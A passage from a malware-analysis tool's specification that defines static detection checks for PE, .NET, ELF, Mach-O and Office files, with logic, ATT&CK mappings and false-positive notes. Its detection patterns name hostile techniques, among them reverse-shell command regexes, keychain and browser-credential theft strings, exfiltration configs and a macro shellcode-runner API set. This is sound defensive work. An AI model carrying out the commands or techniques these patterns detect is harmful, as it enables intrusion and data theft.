`Type:` pe_group · `Sev.:` low · `Cat.:` signature (`11.3/signature/unsigned`) · `ATT&CK:` — · `Lib:` pefile · `Priority:` MVP · `CL:` 3.7
- **Logic:** Hit if the size of `OPTIONAL_HEADER.DATA_DIRECTORY[IMAGE_DIRECTORY_ENTRY_SECURITY]` is 0. (Signature **validity** is not verified in the MVP; see PE-040.)
- **Rationale:** Being unsigned is a weak signal (CL 11.3: +5). Catalog-signed system files also carry no signature.
- **FP:** High (most open-source and internally developed tools are unsigned).

#### PE-029 — Signature timestamp expiry or inconsistent signed area
`Type:` pe_group · `Sev.:` medium · `Cat.:` signature (`11.3/signature/invalid_revoked`) · `ATT&CK:` T1036.001, T1553.002 · `Lib:` signify · `Priority:` NEXT · `CL:` 3.7
- **Logic:** With `signify.authenticode.SignedPEFile`: the authentihash does not match the digest in the signature (the file was modified after signing) → hit; the certificate chain cannot be parsed → hit; the signer certificate is not valid at the signing date and there is no countersignature → hit. **No revocation (CRL/OCSP) lookup is made** (network forbidden); only if a local "abused certificate thumbprint" list (provided via configuration) matches is separate evidence written and the severity becomes high.
- **Rationale:** An invalid signature is a masquerading indicator (CL 3.7).
- **FP:** Low.

#### PE-030 — Missing DllCharacteristics security flags
`Type:` pe_exe, pe_dll (excluding dotnet) · `Sev.:` info → low: ASLR, DEP and CFG are all missing and `MajorLinkerVersion ≥ 11` (modern linker) · `Cat.:` structure · `ATT&CK:` — · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1
- **Logic:** `DYNAMIC_BASE (0x40)`, `NX_COMPAT (0x100)`, `GUARD_CF (0x4000)`. The missing ones are written to the evidence.
- **Rationale:** A hand-crafted PE or a special toolchain. Normal in old compilers; all three missing with a modern linker is an anomaly.
- **FP:** High (info), medium (low).

#### PE-031 — Rich header anomaly
`Type:` pe_exe, pe_dll · `Sev.:` low · `Cat.:` structure (`dedup_key: metadata_anomaly`) · `ATT&CK:` — · `Lib:` pefile · `Priority:` NEXT · `CL:` 4.1, 8.1 SIM-4
- **Logic:** (a) A Rich header exists but the binary is Go/Delphi/MinGW (from GEN-015 or NET/compiler features) → anomaly; (b) the Rich header XOR key recomputed from the DOS header + stub (`pefile` `RICH_HEADER.checksum`) does not match → anomaly; (c) MSVC linker (`MajorLinkerVersion` 6-14) but no Rich header → anomaly.
- **Rationale:** A fake Rich header is a known false-flag method. Weak for risk, valuable for CTI.
- **FP:** Medium.

#### PE-032 — Manifest: administrator privilege or UAC bypass hint
`Type:` pe_exe · `Sev.:` low → medium: `autoElevate=true` (in an unsigned file) or `uiAccess=true` · `Cat.:` capability · `ATT&CK:` T1548.002 · `Lib:` pefile, defusedxml · `Priority:` MVP · `CL:` 4.1
- **Logic:** The `RT_MANIFEST` resource is parsed as XML. `requestedExecutionLevel level="requireAdministrator"` or `"highestAvailable"` → low; `<autoElevate>true</autoElevate>` → medium (only meaningful in Microsoft-signed binaries; in an unsigned one it is an imitation attempt); `uiAccess="true"` → medium.
- **Rationale:** Intent to escalate privileges. Installers frequently ask for administrator rights, hence the low base.
- **FP:** High (low).

#### PE-033 — Checksum mismatch (driver)
`Type:` pe_driver · `Sev.:` medium · `Cat.:` structure · `ATT&CK:` — · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1
- **Logic:** `OPTIONAL_HEADER.CheckSum != pe.generate_checksum()`. Not applied to user-mode PEs (CL 4.1: `CheckSum = 0` is normal).
- **Rationale:** The checksum is mandatory for drivers; a mismatch shows it was patched afterwards.
- **FP:** Low.

#### PE-034 — Non-.NET interpreter/wrapper detection (analysis boundary)
`Type:` pe_group · `Sev.:` info · `Cat.:` meta · `ATT&CK:` — · `Lib:` stdlib · `Priority:` MVP · `CL:` 5
- **Logic:** Ecosystems that limit static analysis depth: PyInstaller, Nuitka (`__compiled__`, `nuitka`), PyArmor (`pyarmor_runtime`, `__pyarmor__`), AutoIt (`AU3!EA06`), Go (`\xff Go buildinf:`), Rust (`/rustc/[0-9a-f]{40}/`), Nim (`NimMain`), Delphi (`Borland`/`Embarcadero` + `DVCLAL`), VB6 (`msvbvm60.dll` import), Electron (`app.asar`). Evidence: ecosystem name + "recommended tool" (from the CL 5 table).
- **Rationale:** Answers the AI's and the analyst's question "why are there so few findings?". GEN-015 is for installers, this check is for languages/wrappers.
- **FP:** Not applicable.

#### PE-035 — Suspicious module paths in a statically linked Go/Rust binary
`Type:` pe_group, elf · `Sev.:` medium → high: a C2 framework module (`sliver`, `merlin`, `havoc`) · `Cat.:` capability (`dedup_key: c2_framework`) · `ATT&CK:` T1071 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 5 (Go row)
- **Logic:** Go `buildinfo` module paths and `.cargo/registry/src/` crate paths are extracted. Suspicious module/crate list: `bishopfox/sliver`, `Ne0nd0g/merlin`, `kbinani/screenshot`, `atotto/clipboard` + `go-ole`, `Binject/go-donut`, `C-Sto/BananaPhone`, `timwhitez/Doge-*`, `D00MFist/Go4aRun`, `chacha20poly1305` + `mitchellh/go-ps` + `net/http` together (loader profile), Rust `litcrypt`, `obfstr`, `memexec`, `syscalls`. Evidence: module path.
- **Rationale:** In Go/Rust binaries the import table is meaningless; capability hints are in the module paths (CL 5).
- **FP:** Medium (`kbinani/screenshot` is also used in legitimate tools; a single module is medium).

#### PE-036 — Binary with an embedded encoded PowerShell / command
`Type:` pe_group · `Sev.:` high · `Cat.:` capability (`11.3/capability/download_cradle`, `dedup_key: download_exec`) · `ATT&CK:` T1059.001, T1105 · `Lib:` stdlib · `Priority:` MVP · `CL:` 3.5
- **Logic:** One of the SCR-007 download-execute patterns or the STR-012 encoded PowerShell pattern in the PE strings (ASCII + UTF-16LE). Evidence: string + offset. (This check is the PE-specific, higher-confidence form of STR-011/STR-012: a full `powershell -enc` command carried inside an EXE.)
- **Rationale:** A compiled binary carrying a full download cradle is a stager/dropper indicator.
- **FP:** Low-medium (administration tools).
- **Suppresses:** STR-011, STR-012 (same string).

#### PE-037 — Suspicious APIs as strings (dynamic resolution candidates)
`Type:` pe_exe, pe_dll · `Sev.:` low → medium: the PE-007 condition is also met (minimal imports) · `Cat.:` capability (`dedup_key: injection`) · `ATT&CK:` T1027.007, T1106 · `Lib:` pefile · `Priority:` MVP · `CL:` 4.1, 6.4 OB-3
- **Logic:** API names from the PE-009/PE-010/PE-017 sets are **not** in the import table but are present as strings (ASCII or UTF-16LE, whole word). ≥ 3 different APIs are required. Evidence: API names + offset.
- **Rationale:** APIs to be resolved with `GetProcAddress` are stored as strings; used to make the import table look clean.
- **FP:** Medium (legitimate software doing dynamic loading). The escalation gains meaning together with minimal imports; since this is a structural feature of the same artifact, no CMB is needed.

#### PE-038 — Raw syscall stubs
`Type:` pe_exe, pe_dll · `Sev.:` medium → high: ≥ 5 stubs · `Cat.:` capability (`dedup_key: defense_tamper`) · `ATT&CK:` T1106, T1562.001 · `Lib:` pefile · `Priority:` NEXT · `CL:` 6.4 OB-3, 6.5 AA-9
- **Logic:** The x64 Nt stub pattern in executable sections: `4C 8B D1 B8 ?? ?? 00 00 0F 05 C3` (mov r10,rcx; mov eax,SSN; syscall; ret) or `4C 8B D1 B8 ?? ?? 00 00 ... 0F 05` (within ≤ 16 bytes). `ntdll.dll` itself (OriginalFilename) is excluded.
- **Rationale:** Direct syscalls are a technique for evading user-mode EDR hooks (the Hell's Gate family).
- **FP:** Low.

#### PE-039 — Crypto + file traversal + extension list (ransomware profile)
`Type:` pe_exe, pe_dll · `Sev.:` medium → high: an STR-020 indicator is also in the text view · `Cat.:` capability (`11.3/capability/ransomware_logic`, `dedup_key: ransomware`) · `ATT&CK:` T1486, T1083 · `Lib:` pefile · `Priority:` MVP · `CL:` 6.9 CP-6
- **Logic:** In the imports (a) file traversal (`findfirstfile` + `findnextfile`) **and** (b) crypto (`cryptencrypt`, `bcryptencrypt`, `cryptgenkey`, `cryptimportkey`, `bcryptgeneratesymmetrickey`) **and** (c) a list of ≥ 20 different document extensions in the text view (`\.(?:docx?|xlsx?|pptx?|pdf|jpg|png|sql|mdb|accdb|bak|vmdk|vhdx?|zip|rar|7z|psd|dwg|txt)\b` at most 32 bytes apart). For static crypto libraries (Go, OpenSSL), (b) is also counted string-based (`AES`, `ChaCha20`, `Salsa20`, `RSA` and the `expand 32-byte k` constant).
- **Rationale:** A file encryption capability profile.
- **FP:** Medium (backup and encryption software).

#### PE-040 — Authenticode signature present (context)
`Type:` pe_group · `Sev.:` info · `Cat.:` signature · `ATT&CK:` — · `Lib:` pefile (MVP), signify (NEXT) · `Priority:` MVP · `CL:` 3.7
- **Logic:** Hit if the security directory is populated. In the MVP the signer CN, issuer and serial can be extracted raw from the PKCS#7 even without `asn1crypto` (with pefile + stdlib, the UTF8String after the `commonName` OID `55 04 03` in the DER). Evidence: signer, issuer, thumbprint. **It is stated explicitly that no verification was done:** "signature present, validity not verified". Score effect: 0 in the MVP (`11.3/signature/valid_unknown`). In the NEXT phase, if verified with signify and the signer is in the local trusted publisher list, `11.3/signature/valid_trusted` (−20) is applied (`trust_signal: true`).
- **Rationale:** Context information; tells the AI the file is "signed". A valid signature ≠ clean (CL 3.7).
- **FP:** Not applicable.

---
### 8.4 NET — .NET assembly

> `Type:` `dotnet`. Metadata is parsed with `dnfile` (optional dependency; otherwise `skipped:missing_dependency`). **No** decompilation is done; checks look at the metadata tables (`TypeRef`, `MemberRef`, `ImplMap`, `ManifestResource`, `CustomAttribute`) and the `#US`/`#Strings` heaps.

#### NET-001 — Obfuscator trace
`Type:` dotnet · `Sev.:` medium · `Cat.:` structure (`11.3/structure/packer`, `dedup_key: packer`) · `ATT&CK:` T1027.002 · `Lib:` dnfile · `Priority:` MVP · `CL:` 4.2
- **Logic:** `TypeDef`/`CustomAttribute` names: `ConfusedByAttribute`, `DotfuscatorAttribute`, `SmartAssembly.Attributes.PoweredByAttribute`, `BabelAttribute`, `Xenocode`, `ObfuscatedByGoliath`, `.NETReactor` traces (`<PrivateImplementationDetails>{GUID}` + many single-letter methods), Eazfuscator (names prefixed with `#=q`), ConfuserEx (a large static constructor in `<Module>` + Unicode names like `ӋӉӉ`). Also a name heuristic: ≥ 30% of TypeDef/MethodDef names are unprintable or contain Unicode control/invisible characters.
- **Rationale:** Obfuscation is also used in legitimate commercial software; in .NET RATs it is very common.
- **FP:** Medium.

#### NET-002 — Reflective assembly loading
`Type:` dotnet · `Sev.:` medium → high: there is also a `ManifestResource` ≥ 32 KB with entropy ≥ 7.2 · `Cat.:` capability (`11.3/capability/injection_shellcode`, `dedup_key: injection`) · `ATT&CK:` T1620 · `Lib:` dnfile · `Priority:` MVP · `CL:` 4.2
- **Logic:** `MemberRef` names: `System.Reflection.Assembly::Load(byte[])` (`SZARRAY u1` in the signature blob), `Assembly::LoadFile`, `AppDomain::Load`, `MethodBase::Invoke` + `get_EntryPoint`, `Activator::CreateInstance` + `Assembly::GetType`, `System.Reflection.Emit.*`. A hit requires `Assembly.Load` or `Emit` + `Invoke`/`EntryPoint`.
- **Rationale:** Fileless multi-stage loading (the AgentTesla/Formbook loader pattern).
- **FP:** Medium (legitimate applications with plugin architectures).

#### NET-003 — Suspicious embedded resource
`Type:` dotnet · `Sev.:` medium → high: the resource content starts with `MZ`/`PK`/gzip · `Cat.:` structure (`11.3/structure/high_entropy_stub`, `dedup_key: embedded_pe`) · `ATT&CK:` T1027.009 · `Lib:` dnfile · `Priority:` MVP · `CL:` 4.2
- **Logic:** `ManifestResource` entries are read. Size ≥ 32 KB and entropy ≥ 7.2, or an image (`.png`/`.bmp`) resource ≥ 256 KB (a pixel steganography candidate), or the first bytes are an executable magic. `.resources` files are parsed in the `System.Resources.ResourceReader` format and the byte[] entries inside them are also evaluated. Executable content is extracted as a child.
- **Rationale:** The payload store of .NET loaders (CL 4.2).
- **FP:** Medium (images, embedded libraries — Costura.Fody `costura.*.dll.compressed`; if Costura is detected, the severity is not escalated and a note is added to the description).

#### NET-004 — Dangerous native API via P/Invoke
`Type:` dotnet · `Sev.:` medium → high: one of the PE-010 patterns is fully met via P/Invoke · `Cat.:` capability (`11.3/capability/injection_shellcode`, `dedup_key: injection`) · `ATT&CK:` T1106, T1055 · `Lib:` dnfile · `Priority:` MVP · `CL:` 4.2
- **Logic:** The `ImplMap` table (DllImport) is read: module + function names are compared with the PE-009/010/012/017 sets. Evidence: `kernel32!VirtualAllocEx` etc.
- **Rationale:** In .NET, P/Invoke is the only route to native injection.
- **FP:** Medium.

#### NET-005 — Known RAT / stealer namespace and string traces
`Type:` dotnet · `Sev.:` high · `Cat.:` capability (`11.3/capability/credential_theft`, `dedup_key: rat_family`) · `ATT&CK:` T1219, T1555 · `Lib:` dnfile · `Priority:` MVP · `CL:` 4.2
- **Logic:** TypeDef namespaces/names and `#US` strings: `AsyncRAT`, `Client.Connection.ClientSocket` + `Pastebin`, `Quasar.Client`, `xClient.Core`, `DcRat`, `XWorm`, `VenomRAT`, `RedLine` (`Entity\d+`, `ScanningArgs`), `AgentTesla` (a configuration with `PW_`/`SMTP_` fields), `Stub.Settings` + `Aes256` + `Por_ts`, `MasterKey` + `Certificate` + `Serversignature` (AsyncRAT-derived config fields). The list is in `patterns/dotnet_families.yaml`.
- **Rationale:** Fixed names coming from the source code of open-source RAT families; they provide family detection. CL 8.1 SIM-8 warning: it shows the family, not the actor.
- **FP:** Low (but these names can also appear in research/training projects).

#### NET-006 — Embedded configuration: SMTP / FTP credentials or webhook
`Type:` dotnet · `Sev.:` high · `Cat.:` capability (`11.3/capability/credential_theft`, `dedup_key: exfil_channel`) · `ATT&CK:` T1048.003, T1567 · `Lib:` dnfile · `Priority:` MVP · `CL:` 4.2
- **Logic:** Among strings belonging to the same type in the `#US` heap: an SMTP host (`smtp\.[a-z0-9.-]+`) + port (`587|465|25`) + an e-mail address + a password-like value; or `ftp://user:pass@`; or an STR-005 webhook/token. Must be found together with a `System.Net.Mail.SmtpClient` or `NetworkCredential` MemberRef. Passwords are masked in the evidence.
- **Rationale:** Hardcoded exfil credentials are a stealer config (CL 4.2 Config class).
- **FP:** Low.
- **Suppresses:** STR-005 (same token).

#### NET-007 — NativeAOT / single-file bundle (analysis boundary)
`Type:` dotnet, pe_exe · `Sev.:` info · `Cat.:` meta · `ATT&CK:` — · `Lib:` pefile · `Priority:` MVP · `CL:` 4.2, 5
- **Logic:** Single-file bundle: the bundle signature in the overlay (`.net core bundle` header; the 32-byte SHA-256 bundle signature `8b 12 02 b9 6a 61 20 38 72 7b 93 02 14 d7 a0 32 13 f5 b9 e6 ef ae 33 18 ee 3b 2d ce 24 b3 6a ae`). NativeAOT: no CLR header, but the `__managed__Main`, `S_P_CoreLib_`, `RhpNewFast` symbols/strings are present.
- **Rationale:** In these formats the IL is either absent or has to be extracted; static visibility is limited.
- **FP:** Not applicable.

---

### 8.5 ELF

> `Type:` `elf`. Parsed with `pyelftools` (otherwise only the header and program headers are read with struct). **`ldd` is never run under any circumstances** (CL 4.3).

#### ELF-001 — RWX segment or executable stack
`Type:` elf · `Sev.:` medium · `Cat.:` structure (`11.3/structure/section_anomaly`) · `ATT&CK:` T1027.002 · `Lib:` pyelftools · `Priority:` MVP · `CL:` 4.3
- **Logic:** `p_flags & (PF_R|PF_W|PF_X) == 7` in `PT_LOAD` segments; or `PT_GNU_STACK` with `p_flags & PF_X`.
- **Rationale:** A packer and shellcode loader indicator; modern compilers do not produce it.
- **FP:** Medium (old toolchains, some JITs).

#### ELF-002 — Missing or corrupt section headers
`Type:` elf · `Sev.:` medium · `Cat.:` structure (`dedup_key: section_anomaly`) · `ATT&CK:` T1027 · `Lib:` pyelftools · `Priority:` MVP · `CL:` 4.3
- **Logic:** `e_shnum == 0`, `e_shoff == 0`, `e_shoff + e_shnum*e_shentsize > file size`, or `e_shstrndx >= e_shnum`. For kernel modules (`ET_REL`), `e_shnum == 0` is always a hit.
- **Rationale:** Deliberate manipulation to break analysis tools (sstrip).
- **FP:** Low-medium (embedded system firmware).

#### ELF-003 — UPX or a known packer
`Type:` elf · `Sev.:` medium · `Cat.:` structure (`11.3/structure/packer`, `dedup_key: packer`) · `ATT&CK:` T1027.002 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.3, 6.1
- **Logic:** The `UPX!` magic (around offset 0xEC and at the end of the file), `$Info: This file is packed with the UPX`, a single RWX `PT_LOAD` segment + global entropy ≥ 7.0. For UPX with a corrupted magic: an `l_info` structure (`checksum`, `magic`, `lsize`, `version`, `format`) heuristic — `version ∈ {11..14}` and `format ∈ {...}` in the 12-byte structure after `PT_LOAD`.
- **Rationale:** Very common in IoT malware; UPX with its magic erased is an evasion indicator.
- **FP:** Medium.

#### ELF-004 — LD_PRELOAD rootkit pattern
`Type:` elf (ET_DYN) · `Sev.:` high · `Cat.:` capability (`11.3/capability/persistence`) · `ATT&CK:` T1574.006, T1014 · `Lib:` pyelftools · `Priority:` MVP · `CL:` 4.3
- **Logic:** The shared object **exports** libc functions in `.dynsym` (`readdir`, `readdir64`, `opendir`, `fopen`, `open`, `stat`, `lstat`, `access`, `unlink`, `accept`, `pam_authenticate`, `pam_get_item`) **and** imports `dlsym`; or the `/etc/ld.so.preload` string is present. At least 3 libc exports are required.
- **Rationale:** The hiding mechanism of a userland rootkit.
- **FP:** Low (debugging/profiling libraries; tools like `libfaketime`).

#### ELF-005 — Persistence and system modification strings
`Type:` elf · `Sev.:` medium · `Cat.:` capability (`11.3/capability/persistence`, `dedup_key: persistence`) · `ATT&CK:` T1053.003, T1543.002, T1098.004 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.3
- **Logic:** `/etc/cron\.`, `/var/spool/cron`, `crontab -`, `/etc/systemd/system/[\w-]+\.service`, `systemctl enable`, `/etc/rc\.local`, `/etc/init\.d/`, `\.bashrc`, `\.profile`, `authorized_keys`, `chattr \+i`, `/etc/ld\.so\.preload`. ≥ 2 different indicators are required.
- **Rationale:** Persistence capability.
- **FP:** Medium (system tools and package managers).
- **Suppresses:** STR-015 (same string).

#### ELF-006 — Botnet / miner / ESXi-targeted strings
`Type:` elf · `Sev.:` high · `Cat.:` capability (`11.3/capability/ransomware_logic` if ESXi, otherwise `dedup_key: botnet`) · `ATT&CK:` T1498, T1110, T1486, T1496 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.3
- **Logic:** Classes: (a) Mirai/Gafgyt: `/bin/busybox` + (`MIRAI`|`ECCHI`|`dvrHelper`|`/proc/net/tcp`|a telnet credential list pattern `\b(?:admin|root|support|user)\b\s*[:\s]\s*\b(?:admin|root|12345|xc3511|vizxv|888888)\b`); (b) DDoS command names `(?:udpplain|syn|ack|greip|greeth|vse|stomp|http)flood|attack_(?:udp|tcp|gre|app)`; (c) ESXi: `esxcli\s+vm\s+process\s+kill`, `vim-cmd\s+vmsvc/power\.off`, a `\.vmdk`, `\.vmx`, `\.vmsn` extension list; (d) STR-006 miner indicators. ≥ 2 indicators of at least one class.
- **Rationale:** The main classes of Linux/IoT threats (CL 4.3).
- **FP:** Low (busybox itself does not trigger class a on its own; an additional indicator is required).
- **Suppresses:** STR-006 (same miner evidence).

#### ELF-007 — Reverse shell / bind shell patterns
`Type:` elf, script_group (sh, py) · `Sev.:` high · `Cat.:` capability (`dedup_key: reverse_shell`) · `ATT&CK:` T1059.004 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5 Shell
- **Logic:** `/dev/tcp/\S+/\d+`, `bash\s+-i\s+>&`, `nc(?:at)?\s+.*-e\s+/bin/(?:ba)?sh`, `socat\s+.*exec:`, `mkfifo\s+/tmp/\S+;\s*.*\|\s*/bin/sh`, `python[23]?\s+-c\s+.*socket.*subprocess.*(?:dup2|pty\.spawn)`, the ELF import combination `socket` + `connect` + `dup2` + `execve` + the `/bin/sh` string.
- **Rationale:** Remote command shell capability; rare in legitimate binaries.
- **FP:** Low (pentest tools).

#### ELF-008 — Kernel module / rootkit indicators
`Type:` elf (ET_REL, with a `.modinfo` section) · `Sev.:` medium → high: `sys_call_table` or kprobe + `kallsyms_lookup_name` · `Cat.:` capability (`dedup_key: kernel`) · `ATT&CK:` T1014, T1547.006 · `Lib:` pyelftools · `Priority:` NEXT · `CL:` 4.3
- **Logic:** The `.modinfo` fields are read (license, author, vermagic). Strings/symbols: `sys_call_table`, `kallsyms_lookup_name`, `register_kprobe`, `ftrace_set_filter_ip`, `filldir`, `tcp4_seq_show`, `hide`, `rootkit`. ≥ 2 indicators are required.
- **Rationale:** A kernel rootkit technique.
- **FP:** Medium (security/monitoring modules, eBPF tools).

#### ELF-009 — Abnormal interpreter (PT_INTERP) or RPATH
`Type:` elf · `Sev.:` medium · `Cat.:` structure · `ATT&CK:` T1574.006 · `Lib:` pyelftools · `Priority:` NEXT · `CL:` 4.3
- **Logic:** The `PT_INTERP` value is not in the standard list (`/lib64/ld-linux-x86-64.so.2`, `/lib/ld-linux*.so.*`, `/lib/ld-musl-*.so.1`, `/system/bin/linker(64)`, `/lib/ld.so.1`, `/libexec/ld-elf.so.1`), or `DT_RPATH`/`DT_RUNPATH` contains `/tmp`, `/dev/shm`, `/var/tmp` or `.`.
- **Rationale:** A custom loader or library hijacking.
- **FP:** Low-medium (Nix/Guix, embedded systems).

---

### 8.6 MAC — Mach-O (basic)

> `Type:` `macho`. This family is a **next phase** pack (PRD 2.2). The header and load commands are read with `struct` (or with the optional `lief`). In a fat binary every slice is evaluated as a separate artifact.

#### MAC-001 — Ad-hoc signature or no signature
`Type:` macho · `Sev.:` low · `Cat.:` signature (`11.3/signature/unsigned`) · `ATT&CK:` T1553.002 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 3.7, 4.4
- **Logic:** No `LC_CODE_SIGNATURE` → unsigned. If present, CodeDirectory `flags & 0x2` (CS_ADHOC) in the SuperBlob → ad-hoc. Empty Team ID.
- **Rationale:** Ad-hoc signatures are common in macOS stealers; also normal in developer tools.
- **FP:** High.

#### MAC-002 — Dangerous entitlement
`Type:` macho · `Sev.:` medium · `Cat.:` capability · `ATT&CK:` T1553.001 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.4
- **Logic:** In the entitlements blob (XML plist): `com.apple.security.cs.disable-library-validation`, `com.apple.security.cs.allow-unsigned-executable-memory`, `com.apple.security.get-task-allow` (in a distribution binary), `com.apple.security.cs.allow-dyld-environment-variables`.
- **Rationale:** Permissions that allow code injection or loading unsigned code.
- **FP:** Medium (frequently used by Electron applications).

#### MAC-003 — macOS stealer patterns
`Type:` macho, script_group (sh), AppleScript text · `Sev.:` medium → high: ≥ 3 different indicators · `Cat.:` capability (`11.3/capability/credential_theft`, `dedup_key: credential_theft`) · `ATT&CK:` T1555.001, T1056.002, T1059.002 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.4
- **Logic:** `osascript\s+-e`, `display dialog.*hidden answer`, `security\s+(?:find-generic-password|dump-keychain)`, `Library/Keychains/login\.keychain`, `Library/Application Support/(?:Google/Chrome|BraveSoftware|Firefox)`, `xattr\s+-c`, `curl\s+-[sSo]+\s+/tmp/`, `ditto\s+-c\s+-k`, `/Library/Cookies`.
- **Rationale:** The shared pattern of families such as AMOS/Atomic and Banshee (CL 4.4).
- **FP:** Low-medium.

#### MAC-004 — dylib hijacking / weak loading
`Type:` macho · `Sev.:` low · `Cat.:` structure · `ATT&CK:` T1574.004 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.4
- **Logic:** A `LC_LOAD_WEAK_DYLIB` target starts with `@rpath/` and the `LC_RPATH` entries contain a writable location such as `/tmp`, `/Users/Shared` or one outside `@loader_path/../`; or `LC_REEXPORT_DYLIB` + a system library with the same name.
- **Rationale:** Dylib proxy/hijack capability.
- **FP:** Medium.

#### MAC-005 — RWX segment
`Type:` macho · `Sev.:` medium · `Cat.:` structure (`11.3/structure/section_anomaly`) · `ATT&CK:` T1027.002 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.4
- **Logic:** `LC_SEGMENT(_64)` `initprot` or `maxprot` = 7 (excluding `__PAGEZERO`) or the `MH_ALLOW_STACK_EXECUTION` header flag.
- **Rationale:** Self-modifying code or shellcode execution.
- **FP:** Medium.

---
### 8.7 OFF — Microsoft Office (OLE2 / OOXML)

> `Type:` the `office` group (`ole_office`, `ooxml`) and `vba_source` for VBA source. OLE2 is read with `olefile`, VBA with `olevba` (oletools); OOXML with `zipfile` + `defusedxml`. VBA source is produced as a `vba_source` child (6.3), so VBA keyword checks can also be reported independently of the document. The VBA checks below are defined for both `office` and `vba_source`; **for the same VBA code, the finding is produced only on the `vba_source` artifact** (at document level it returns `passed`) — that way no duplicate findings arise and the location (module name) is clear.

#### OFF-001 — VBA macro project present
`Type:` office · `Sev.:` medium · `Cat.:` capability · `ATT&CK:` T1059.005 · `Lib:` oletools · `Priority:` MVP · `CL:` 4.6 A
- **Logic:** In OLE2, a `VBA/` storage or a `_VBA_PROJECT` stream; in OOXML, a `vbaProject.bin` part (under `word/`, `xl/`, `ppt/`) or a `vbaProject` content type in `[Content_Types].xml`. Evidence: module names and count.
- **Rationale:** A macro is not malicious on its own, but it is the main carrier of Office-based attacks (CL 4.6, 9.2 post-macro era).
- **FP:** Medium (corporate macro-enabled templates).

#### OFF-002 — Auto-executing macro trigger
`Type:` vba_source · `Sev.:` high · `Cat.:` capability (`11.3/capability/autoexec_doc`, `dedup_key: autoexec`) · `ATT&CK:` T1204.002, T1059.005 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.6 B
- **Logic:** `^\s*(?:Private\s+|Public\s+)?Sub\s+(AutoOpen|Auto_Open|AutoExec|AutoNew|AutoClose|Auto_Close|AutoExit|Document_Open|Document_Close|Document_New|Document_BeforeClose|Workbook_Open|Workbook_Activate|Workbook_BeforeClose|Presentation_Open|App_\w+|\w+_Layout|\w+_Painted|\w+_GotFocus|\w+_Change|\w+_Click|\w+_MouseMove|InkPicture\d*_Painted|Frame\d*_Layout|MultiPage\d*_Layout)\b` (multiline). Evidence: trigger name + module.
- **Rationale:** Running code without user interaction (the first half of the PRD FR-26 "AutoOpen + Shell" example).
- **FP:** Medium (corporate macros may use `Workbook_Open`).

#### OFF-003 — Command execution in a macro
`Type:` vba_source · `Sev.:` high · `Cat.:` capability (`11.3/capability/download_cradle`, `dedup_key: lolbin_exec`) · `ATT&CK:` T1059.005, T1059.003 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.6 B
- **Logic:** `\bShell\s*\(?`, `WScript\.Shell`, `\.Run\b`, `\.Exec\b`, `ShellExecute`, `Shell\.Application`, `Win32_Process`.*`Create`, `CreateObject\(\s*"MMC20\.Application"`, `\.ShellExecute\b`, `MacScript`, `AppleScriptTask`.
- **Rationale:** The macro's capability to run operating system commands.
- **FP:** Low-medium.
- **Suppresses:** STR-011 (same string).

#### OFF-004 — Download / network / file writing in a macro
`Type:` vba_source · `Sev.:` medium → high: OFF-003 evidence is also in the same module (same artifact) · `Cat.:` capability (`11.3/capability/download_cradle`, `dedup_key: download_exec`) · `ATT&CK:` T1105 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.6 B
- **Logic:** `URLDownloadToFile`, `MSXML2\.(?:Server)?XMLHTTP`, `WinHttp\.WinHttpRequest`, `Microsoft\.XMLHTTP`, `InternetExplorer\.Application`, `ADODB\.Stream`.*`SaveToFile`, `\.responseBody`, `Open\s+.*\s+For\s+(?:Binary|Output)\s+As`, `Put\s+#`. Note: since the OFF-003 evidence is in the same `vba_source` artifact, the escalation condition counts as "a feature of the same artifact"; no separate CMB is needed. CMB-001 can additionally raise it to critical at document level.
- **Rationale:** A downloader macro profile.
- **FP:** Medium.

#### OFF-005 — Win32 API declarations in a macro (shellcode runner)
`Type:` vba_source · `Sev.:` medium → critical: all three of the `VirtualAlloc`(`Ex`) + (`RtlMoveMemory` or `WriteProcessMemory`) + (`CreateThread` or `CreateRemoteThread` or a callback API) declarations · `Cat.:` capability (`11.3/capability/injection_shellcode`, `dedup_key: injection`) · `ATT&CK:` T1106, T1055 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.6 B
- **Logic:** `Declare\s+(?:PtrSafe\s+)?(?:Function|Sub)\s+(\w+)\s+Lib\s+"(kernel32|ntdll|user32|advapi32)(?:\.dll)?"(?:\s+Alias\s+"(\w+)")?`. If there is an alias, the alias name is used as the API name. Evidence: API names.
- **Rationale:** Allocating memory, copying code and starting a thread from inside a macro is a known shellcode execution pattern with no legitimate counterpart (CL 4.6 B).
- **FP:** Low (practically none at critical level; a single `Declare` can be seen in legitimate macros — medium).

#### OFF-006 — Obfuscation indicators in a macro
`Type:` vba_source · `Sev.:` medium → high: ≥ 3 different techniques · `Cat.:` capability (`11.3/capability/layered_obfuscation`, `dedup_key: obfuscation`) · `ATT&CK:` T1027, T1140 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.6 B
- **Logic:** Techniques (each one counts): (a) `Chr[W$B]?\(\s*\d+\s*[-+*\\/^]?\s*\d*\s*\)` ≥ 20 times; (b) `StrReverse\(`; (c) `Replace\(` ≥ 10 times; (d) ≥ 50 `&` concatenations on one line or in one expression; (e) `CallByName`; (f) a long hex/base64 string (≥ 200) inside a VBA literal; (g) ≥ 50% of variable names are random with ≥ 15 characters (`[a-zA-Z]{15,}` and vowel ratio < 20%); (h) `Environ\(`; (i) reading `.Caption`/`.Tag`/`.ControlTipText`/`ActiveDocument.Variables`/`CustomDocumentProperties` (storing the payload in a form/property).
- **Rationale:** Obfuscation points to an intent to evade detection.
- **FP:** Medium (a single technique is seen in legitimate macros; hence the medium base).

#### OFF-007 — VBA stomping (P-code / source mismatch)
`Type:` office · `Sev.:` high · `Cat.:` capability (`11.3/capability/layered_obfuscation`) · `ATT&CK:` T1027 · `Lib:` oletools · `Priority:` NEXT · `CL:` 4.6 B
